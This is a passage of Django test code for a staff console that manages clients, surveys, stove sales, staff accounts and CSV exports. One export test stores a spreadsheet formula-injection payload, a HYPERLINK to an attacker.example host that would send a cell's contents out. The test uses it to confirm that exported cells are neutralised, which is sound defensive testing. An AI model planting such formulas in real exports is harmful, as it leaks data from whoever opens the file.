    def test_the_form_opens_in_the_browser(self):
        response = self.client.get(self.url)
        self.assertEqual(response["Content-Type"], "application/pdf")
        self.assertTrue(response["Content-Disposition"].startswith("inline"))
        self.assertIn("default-src 'none'", response["Content-Security-Policy"])
        self.assertEqual(b"".join(response.streaming_content), b"%PDF-1.4 signed")

    def test_asked_to_download_it_downloads(self):
        response = self.client.get(self.url + "?download=1")
        self.assertTrue(response["Content-Disposition"].startswith("attachment"))

    def test_a_form_that_is_not_a_pdf_or_picture_downloads(self):
        self.survey.pdf_file.save("form.txt", ContentFile(b"plain"))
        response = self.client.get(self.url)
        self.assertTrue(response["Content-Disposition"].startswith("attachment"))



class DraftTests(TestCase):
    """
    A new client, survey or sale saved as a draft on the device and sent
    later: the form carries a key, and a key is saved only once.
    """

    KEY = "0f1e2d3c-4b5a-4968-8776-655443322110"

    def setUp(self):
        self.client.force_login(make_user("draft-admin", rank=roles.ADMINISTRATOR))
        self.stove = Product.objects.create(title="Green ICS double", quantity=10)

    def add_client(self, key=KEY, **extra):
        return self.client.post(registry.get("clients").create_url(), {
            "name": "Drafted household", "status": "created", "cns_draft": key,
            **no_rows("clientimage"), **extra,
        })

    def sell(self, key=KEY, quantity=3):
        return self.client.post(registry.get("sales").create_url(), {
            "client": "", "product": self.stove.pk, "region": "", "quantity": quantity,
            "price": "", "sold_on": "", "status": "created", "notes": "", "cns_draft": key,
            **no_rows("saleimage"),
        })

    def test_the_new_forms_carry_a_key_and_a_save_as_draft_button(self):
        for slug in ("clients", "surveys", "sales"):
            body = self.client.get(registry.get(slug).create_url()).content.decode()
            self.assertIn('name="cns_draft"', body, slug)
            self.assertIn("data-cns-keep", body, slug)

    def test_other_forms_and_changes_have_no_drafts(self):
        self.assertNotIn('name="cns_draft"', self.client.get(registry.get("products").create_url()).content.decode())
        self.add_client()
        household = Household.objects.get()
        body = self.client.get(registry.get("clients").edit_url(household.pk)).content.decode()
        self.assertNotIn('name="cns_draft"', body)

    def test_a_draft_sent_twice_is_saved_once(self):
        self.assertEqual(self.add_client().status_code, 302)
        again = self.add_client()
        self.assertEqual(again.status_code, 302)
        self.assertEqual(Household.objects.filter(name="Drafted household").count(), 1)
        page = self.client.get(again["Location"]).content.decode()
        self.assertIn("already been sent", page)

    def test_a_sale_sent_twice_takes_its_stock_once(self):
        self.sell()
        self.sell()
        self.assertEqual(Sale.objects.count(), 1)
        self.assertEqual(Product.objects.get(pk=self.stove.pk).quantity, 7)

    def test_the_next_page_names_the_draft_that_arrived_once(self):
        response = self.add_client()
        self.assertIn(f'data-sent="{self.KEY}"', self.client.get(response["Location"]).content.decode())
        self.assertIn('data-sent=""', self.client.get(response["Location"]).content.decode())

    def test_a_form_with_a_problem_keeps_its_key_and_is_not_counted_as_sent(self):
        response = self.sell(quantity=11)
        self.assertEqual(response.status_code, 400)
        self.assertIn(f'name="cns_draft" value="{self.KEY}"', response.content.decode())
        self.assertEqual(self.sell().status_code, 302)
        self.assertEqual(Sale.objects.count(), 1)

    def test_a_key_that_is_not_one_is_ignored(self):
        self.add_client(key="<b>")
        self.add_client(key="<b>")
        self.assertEqual(Household.objects.filter(name="Drafted household").count(), 2)

    def test_the_offline_worker_is_served_from_the_office(self):
        self.client.logout()
        response = self.client.get(reverse("console:worker"))
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response["Content-Type"], "text/javascript")
        self.assertEqual(response["Cache-Control"], "no-cache")
        body = response.content.decode()
        for slug in ("clients", "surveys", "sales"):
            self.assertIn(f'"{registry.get(slug).create_url()}"', body)
        self.assertNotIn(registry.get("products").create_url(), body)
        self.assertIn(f'var SIGN_OUT = "{reverse("console:logout")}"', body)

@override_settings(ENQUIRY_EMAIL_ENABLED=True, EMAIL_BACKEND="django.core.mail.backends.locmem.EmailBackend")
class ForgotPasswordTests(TestCase):
    """A forgotten password: an emailed link, then a new password, as the old panel had."""

    def setUp(self):
        self.user = make_user("forgetful", rank=roles.EDITOR)
        self.user.email = "forgetful@example.test"
        self.user.save()

    def ask(self, email):
        return self.client.post(reverse("console:password_reset"), {"email": email})

    def test_sign_in_offers_it(self):
        body = self.client.get(reverse("console:login")).content.decode()
        self.assertIn(reverse("console:password_reset"), body)

    def test_a_link_comes_by_email_and_sets_a_new_password(self):
        from django.core import mail

        response = self.ask("Forgetful@example.test")
        self.assertRedirects(response, reverse("console:password_reset_done"))
        [message] = mail.outbox
        self.assertEqual(message.to, ["forgetful@example.test"])
        link = next(line for line in message.body.splitlines() if "/password/reset/" in line)
        path = link.split("testserver", 1)[1]
        form = self.client.get(path, follow=True)
        self.assertContains(form, "Choose a new password")
        response = self.client.post(form.redirect_chain[-1][0], {
            "new_password1": "Pw-brand-new-5521", "new_password2": "Pw-brand-new-5521",
        })
        self.assertRedirects(response, reverse("console:password_reset_complete"))
        self.user.refresh_from_db()
        self.assertTrue(self.user.check_password("Pw-brand-new-5521"))
        # And the link works once.
        self.assertContains(self.client.get(path, follow=True), "has been used or is too old")

    def test_an_address_with_no_console_account_gets_nothing_and_learns_nothing(self):
        from django.core import mail

        User.objects.create_user("visitor", email="visitor@example.test", password="Pw-visit-1234")
        for email in ("visitor@example.test", "nobody@example.test"):
            self.assertRedirects(self.ask(email), reverse("console:password_reset_done"))
        self.assertEqual(mail.outbox, [])

    def test_too_many_requests_stop_being_answered(self):
        with override_settings(CONSOLE_LOGIN_MAX_ATTEMPTS=2):
            self.ask("forgetful@example.test")
            self.ask("forgetful@example.test")
            self.assertEqual(self.ask("forgetful@example.test").status_code, 429)

    def test_with_no_mail_server_it_says_to_ask_an_administrator(self):
        with override_settings(ENQUIRY_EMAIL_ENABLED=False):
            body = self.client.get(reverse("console:password_reset")).content.decode()
        self.assertIn("Ask an administrator", body)
        self.assertNotIn('name="email"', body)


class ProfileTests(TestCase):
    """Your own profile: name, email, phone and photograph."""

    def setUp(self):
        self.private = tempfile.mkdtemp(prefix="gssl-private-")
        self.addCleanup(shutil.rmtree, self.private, True)
        self.settings = override_settings(PRIVATE_ROOT=self.private)
        self.settings.enable()
        self.addCleanup(self.settings.disable)
        self.user = holder_of("Field officer", "profile-officer")
        self.client.force_login(self.user)

    def save(self, **extra):
        return self.client.post(reverse("console:profile"), {
            "account-first_name": "Rafiq", "account-last_name": "Islam",
            "account-email": "rafiq@example.test", "profile-phone": "01711000000", **extra,
        })

    def test_anyone_signed_in_has_one(self):
        body = self.client.get(reverse("console:profile")).content.decode()
        self.assertIn("profile-officer", body)
        self.assertIn("Field officer", body)
        self.assertIn(reverse("console:password_change"), body)

    def test_it_saves_name_email_phone_and_photo(self):
        from .models import StaffProfile

        photo = SimpleUploadedFile("me.jpg", jpeg(), content_type="image/jpeg")
        self.assertRedirects(self.save(**{"profile-photo": photo}), reverse("console:profile"))
        self.user.refresh_from_db()
        self.assertEqual((self.user.first_name, self.user.email), ("Rafiq", "rafiq@example.test"))
        profile = StaffProfile.objects.get(user=self.user)
        self.assertEqual(profile.phone, "01711000000")
        # The menu shows the photograph, and colleagues can see it.
        body = self.client.get(reverse("console:dashboard")).content.decode()
        url = reverse("console:staff_photo", args=[self.user.pk])
        self.assertIn(url, body)
        self.assertEqual(self.client.get(url)["Content-Type"], "image/jpeg")

    def test_an_address_another_account_uses_is_refused(self):
        User.objects.create_user("other", email="rafiq@example.test")
        self.assertEqual(self.save().status_code, 400)

    def test_the_role_cannot_be_changed_here(self):
        self.save(**{"account-is_superuser": "on", "account-username": "boss"})
        self.user.refresh_from_db()
        self.assertFalse(self.user.is_superuser)
        self.assertEqual(self.user.username, "profile-officer")


class SuperAdminAccountTests(TestCase):
    """Nobody but a super admin changes a super admin's account, and nobody
    sets a super admin's password for them."""

    @classmethod
    def setUpTestData(cls):
        cls.boss = User.objects.create_superuser("owner", "owner@example.test", "Owner-pw-5521")
        cls.office = holder_of("Office admin", "office-admin")

    def setUp(self):
        self.client.force_login(self.office)
        self.staff = registry.get("staff")

    def assertPasswordKept(self):
        self.boss.refresh_from_db()
        self.assertTrue(self.boss.check_password("Owner-pw-5521"))

    def test_nobody_sets_a_super_admins_password(self):
        other = User.objects.create_superuser("second", "second@example.test", "Second-pw-7731")
        new = {"new_password1": "Taken-pw-9931", "new_password2": "Taken-pw-9931"}
        for who in (self.office, other):
            self.client.force_login(who)
            response = self.client.post(reverse("console:staff_password", args=[self.boss.pk]), new)
            self.assertEqual(response.status_code, 403)
        self.assertPasswordKept()

    def test_the_set_password_button_is_not_offered(self):
        self.client.force_login(User.objects.create_superuser("second", "s@example.test", "Second-pw-7731"))
        response = self.client.get(self.staff.edit_url(self.boss.pk))
        self.assertNotContains(response, reverse("console:staff_password", args=[self.boss.pk]))

    def test_an_office_admin_cannot_change_a_super_admins_address(self):
        response = self.client.get(self.staff.edit_url(self.boss.pk))
        self.assertRedirects(response, self.staff.view_url(self.boss.pk))
        response = self.client.post(self.staff.edit_url(self.boss.pk), {
            "username": "owner", "email": "taken@example.test", "role": str(roles.VIEWER),
            "is_active": "on",
        })
        self.assertEqual(response.status_code, 403)
        self.boss.refresh_from_db()
        self.assertEqual(self.boss.email, "owner@example.test")

    def test_an_office_admin_cannot_delete_a_super_admin(self):
        self.assertEqual(self.client.get(self.staff.delete_url(self.boss.pk)).status_code, 403)
        self.assertEqual(self.client.post(self.staff.delete_url(self.boss.pk)).status_code, 403)
        self.assertTrue(User.objects.filter(pk=self.boss.pk).exists())

    def test_the_read_only_page_shows_no_password_hash(self):
        response = self.client.get(self.staff.view_url(self.boss.pk))
        self.assertEqual(response.status_code, 200)
        self.assertNotContains(response, self.boss.password.split("$")[-1])

    def test_an_old_version_cannot_put_back_an_old_password(self):
        from . import revisions
        from .models import Revision

        revisions.record(self.boss, note="saved")
        kept = Revision.objects.filter(model_label="auth.user", object_id=str(self.boss.pk)).first()
        self.assertNotIn("password", kept.data)

        self.boss.set_password("Owner-pw-6642")
        self.boss.save()
        # An office admin may not restore it at all.
        response = self.client.post(reverse("console:restore", args=["staff", self.boss.pk, kept.pk]))
        self.assertEqual(response.status_code, 403)
        # A super admin may, and the password stays the one set last.
        self.client.force_login(self.boss)
        self.client.post(reverse("console:restore", args=["staff", self.boss.pk, kept.pk]))
        self.boss.refresh_from_db()
        self.assertTrue(self.boss.check_password("Owner-pw-6642"))
        self.assertTrue(self.boss.is_superuser)

    def test_the_office_admin_still_manages_other_staff(self):
        target = make_user("helper", roles.EDITOR)
        response = self.client.post(
            reverse("console:staff_password", args=[target.pk]),
            {"new_password1": "Helper-pw-9931", "new_password2": "Helper-pw-9931"},
        )
        self.assertEqual(response.status_code, 302)
        target.refresh_from_db()
        self.assertTrue(target.check_password("Helper-pw-9931"))


class TrashAccessTests(TestCase):
    """The trash shows and puts back only what the person may delete."""

    def setUp(self):
        self.boss = User.objects.create_superuser("owner", "owner@example.test", "Owner-pw-5521")
        self.client.force_login(self.boss)
        gone = make_user("left", roles.ADMINISTRATOR)
        self.client.post(registry.get("staff").delete_url(gone.pk))
        from .models import Revision
        self.copy = Revision.objects.get(note="deleted", object_label="left")

    def test_a_publisher_neither_sees_nor_restores_a_staff_account(self):
        self.client.force_login(make_user("web-editor", roles.PUBLISHER))
        self.assertNotContains(self.client.get(reverse("console:trash")),
                               reverse("console:trash_restore", args=[self.copy.pk]))
        response = self.client.post(reverse("console:trash_restore", args=[self.copy.pk]))
        self.assertEqual(response.status_code, 403)
        self.assertFalse(User.objects.filter(username="left").exists())

    def test_a_super_admin_still_can(self):
        self.assertContains(self.client.get(reverse("console:trash")),
                            reverse("console:trash_restore", args=[self.copy.pk]))
        self.client.post(reverse("console:trash_restore", args=[self.copy.pk]))
        back = User.objects.get(username="left")
        self.assertFalse(back.has_usable_password(), "a restored account needs a new password")

    def test_an_office_admin_cannot_bring_back_a_super_admin(self):
        other = User.objects.create_superuser("second", "second@example.test", "Second-pw-7731")
        self.client.post(registry.get("staff").delete_url(other.pk))
        from .models import Revision
        copy = Revision.objects.get(note="deleted", object_label="second")
        self.client.force_login(holder_of("Office admin", "office-admin"))
        self.assertNotContains(self.client.get(reverse("console:trash")),
                               reverse("console:trash_restore", args=[copy.pk]))
        self.assertEqual(self.client.post(reverse("console:trash_restore", args=[copy.pk])).status_code, 403)


class ExportFormulaTests(TestCase):
    """A cell typed by a visitor opens in a spreadsheet as words, not a formula."""

    def test_formula_looking_text_is_neutralised(self):
        from apps.website.models import Enquiry

        Enquiry.objects.create(
            name='=HYPERLINK("https://attacker.example/?d="&C2,"Open")',
            email="visitor@example.test", message="@SUM(1+1)",
        )
        self.client.force_login(User.objects.create_superuser("owner", "o@example.test", "Owner-pw-5521"))
        text = self.client.get(registry.get("enquiries").url() + "export.csv").content.decode()
        self.assertIn("'=HYPERLINK", text)
        self.assertIn("'@SUM", text)
        self.assertNotIn(',"=HYPERLINK', text)

    def test_numbers_stay_numbers(self):
        from .views.files import ModuleExportView

        class Row:
            longitude = -1.5
            count = -3
            name = "-3 people"

        self.assertEqual(ModuleExportView.value(Row(), "longitude"), "-1.5")
        self.assertEqual(ModuleExportView.value(Row(), "count"), "-3")
        self.assertEqual(ModuleExportView.value(Row(), "name"), "'-3 people")


class LegacyFormButtonTests(TestCase):
    """
    A record imported from the old system keeps its signed form on that
    server: the import links rather than copies. The button has to follow the
    link, or every imported record shows "no form" while the form exists.
    """

    def setUp(self):
        self.client.force_login(make_user("legacy-forms", rank=roles.ADMINISTRATOR))

    def a_client(self, **kwargs):
        from apps.operations.models import Client

        return Client.objects.create(name="Rabea Begum", **kwargs)

    def body(self):
        return self.client.get(registry.get("clients").url()).content.decode()

    def test_a_legacy_form_is_offered(self):
        self.a_client(legacy_pdf="https://ics.greensparksolutions.com/media/forms/1.pdf")
        body = self.body()
        self.assertIn("https://ics.greensparksolutions.com/media/forms/1.pdf", body)
        self.assertNotIn("none yet", body)

    def test_a_record_with_no_form_at_all_is_still_greyed_out(self):
        self.a_client()
        self.assertIn("none yet", self.body())

    def test_an_uploaded_form_wins_over_the_old_link(self):
        """
        Once a form is uploaded here it is served through the permission
        check, not fetched from a server we no longer control.
        """
        obj = self.a_client(legacy_pdf="https://ics.greensparksolutions.com/media/old.pdf")
        obj.pdf_file.name = "forms/signed.pdf"
        obj.save(update_fields=["pdf_file"])
        body = self.body()
        self.assertIn(f"/{obj.pk}/", body)
        self.assertNotIn("media/old.pdf", body)


class LegacyRecordBlockTests(TestCase):
    """
    What the old system still holds for a record, shown in the Photographs
    step of its form -- where somebody looking for photographs will be, rather
    than in a box of its own at the top.
    """

    def setUp(self):
        self.client.force_login(make_user("legacy-block", rank=roles.ADMINISTRATOR))

    def a_client(self, **kwargs):
        from apps.operations.models import Client

        return Client.objects.create(name="Rabea Begum", **kwargs)

    def screen(self, obj):
        from django.urls import reverse

        return self.client.get(
            reverse("console:edit", args=["clients", obj.pk])
        ).content.decode()

    def test_the_photographs_are_shown(self):
        shots = [
            "https://ics.greensparksolutions.com/media/clients/1.jpg",
            "https://ics.greensparksolutions.com/media/clients/2.jpg",
        ]
        body = self.screen(self.a_client(legacy_images=shots))
        self.assertIn("Already taken, on the old system", body)
        for shot in shots:
            with self.subTest(shot=shot):
                self.assertIn(shot, body)

    def test_the_signed_form_is_offered(self):
        obj = self.a_client(legacy_pdf="https://ics.greensparksolutions.com/media/f.pdf")
        body = self.screen(obj)
        self.assertIn("https://ics.greensparksolutions.com/media/f.pdf", body)
        self.assertIn("Signed form", body)

    def test_a_record_with_nothing_old_shows_no_block(self):
        self.assertNotIn("Already taken, on the old system", self.screen(self.a_client()))

    def test_the_console_allows_that_host_for_images_and_the_site_does_not(self):
        """
        A photograph on another server needs its host in img-src, or the
        browser refuses to paint it. Only the console's policy is widened.
        """
        from django.conf import settings

        self.assertIn("ics.greensparksolutions.com", settings.CONTENT_SECURITY_POLICY_CONSOLE)
        self.assertNotIn("ics.greensparksolutions.com", settings.CONTENT_SECURITY_POLICY)


class SignedFormStepTests(TestCase):
    """
    The signed form has a step of its own. It was at the foot of "Who
    registered them", which is not where anyone looks for it.
    """

    def setUp(self):
        self.client.force_login(make_user("form-step", rank=roles.ADMINISTRATOR))

    def screen(self, obj, slug="clients"):
        from django.urls import reverse

        return self.client.get(reverse("console:edit", args=[slug, obj.pk])).content.decode()

    def test_clients_have_a_signed_form_step(self):
        from apps.operations.models import Client

        body = self.screen(Client.objects.create(name="Rabea Begum"))
        self.assertIn('data-cns-step="Signed form"', body)

    def test_surveys_have_one_too(self):
        body = self.screen(Survey.objects.create(name="Rahima Begum"), "surveys")
        self.assertIn('data-cns-step="Signed form"', body)

    def test_a_form_already_on_file_is_offered_there(self):
        from apps.operations.models import Client

        obj = Client.objects.create(
            name="Rabea Begum",
            legacy_pdf="https://ics.greensparksolutions.com/media/f.pdf",
        )
        body = self.screen(obj)
        step = body[body.index('data-cns-step="Signed form"'):]
        self.assertIn("There is a signed form on this record", step[:1500])
        self.assertIn("https://ics.greensparksolutions.com/media/f.pdf", step[:1500])

    def test_nothing_is_offered_when_there_is_no_form(self):
        from apps.operations.models import Client

        body = self.screen(Client.objects.create(name="No form"))
        self.assertNotIn("There is a signed form on this record", body)


class ProductPhotographTests(TestCase):
    """
    A product's pictures are rows of their own on the old system. Until the
    files are copied across the product keeps their addresses, so the panel
    has something to show rather than an empty Photographs step.
    """

    def setUp(self):
        self.client.force_login(make_user("product-shots", rank=roles.ADMINISTRATOR))

    def test_the_old_pictures_are_shown_on_the_product(self):
        from django.urls import reverse
        from apps.operations.models import Product

        shot = "https://ics.greensparksolutions.com/media/products/stove.jpg"
        product = Product.objects.create(title="Green ICS", legacy_images=[shot])
        body = self.client.get(
            reverse("console:edit", args=["products", product.pk])
        ).content.decode()
        self.assertIn("Already taken, on the old system", body)
        self.assertIn(shot, body)

    def test_a_product_with_none_shows_nothing(self):
        from django.urls import reverse
        from apps.operations.models import Product

        product = Product.objects.create(title="Green ICS")
        body = self.client.get(
            reverse("console:edit", args=["products", product.pk])
        ).content.decode()
        self.assertNotIn("Already taken, on the old system", body)


class ProductPictureColumnTests(TestCase):
    """The products list shows the stove, the way the old panel did."""

    def setUp(self):
        self.client.force_login(make_user("product-col", rank=roles.ADMINISTRATOR))

    def list_body(self):
        from django.urls import reverse

        return self.client.get(reverse("console:list", args=["products"])).content.decode()

    def test_a_product_on_the_old_server_still_shows_its_picture(self):
        from apps.operations.models import Product

        shot = "https://ics.greensparksolutions.com/media/products/single.jpg"
        Product.objects.create(title="Single Burner Stove", legacy_images=[shot])
        self.assertIn(shot, self.list_body())

    def test_a_product_with_no_picture_is_not_a_broken_image(self):
        from apps.operations.models import Product

        Product.objects.create(title="Double Burner Stove")
        body = self.list_body()
        self.assertIn("Double Burner Stove", body)
        self.assertNotIn('<img class="cns-thumb" src=""', body)

    def test_the_list_asks_for_the_photographs_once(self):
        """
        The column reads rows hanging off each product. Without the prefetch
        that is a query per row, which is how a list gets slow quietly.
        """
        from apps.operations.models import Product

        from django.db import connection
        from django.test.utils import CaptureQueriesContext

        Product.objects.bulk_create([Product(title=f"A{n}") for n in range(3)])
        self.list_body()  # the first render warms the session and permissions
        with CaptureQueriesContext(connection) as few:
            self.list_body()
        Product.objects.bulk_create([Product(title=f"B{n}") for n in range(6)])
        with CaptureQueriesContext(connection) as many:
            self.list_body()
        self.assertEqual(len(few.captured_queries), len(many.captured_queries))
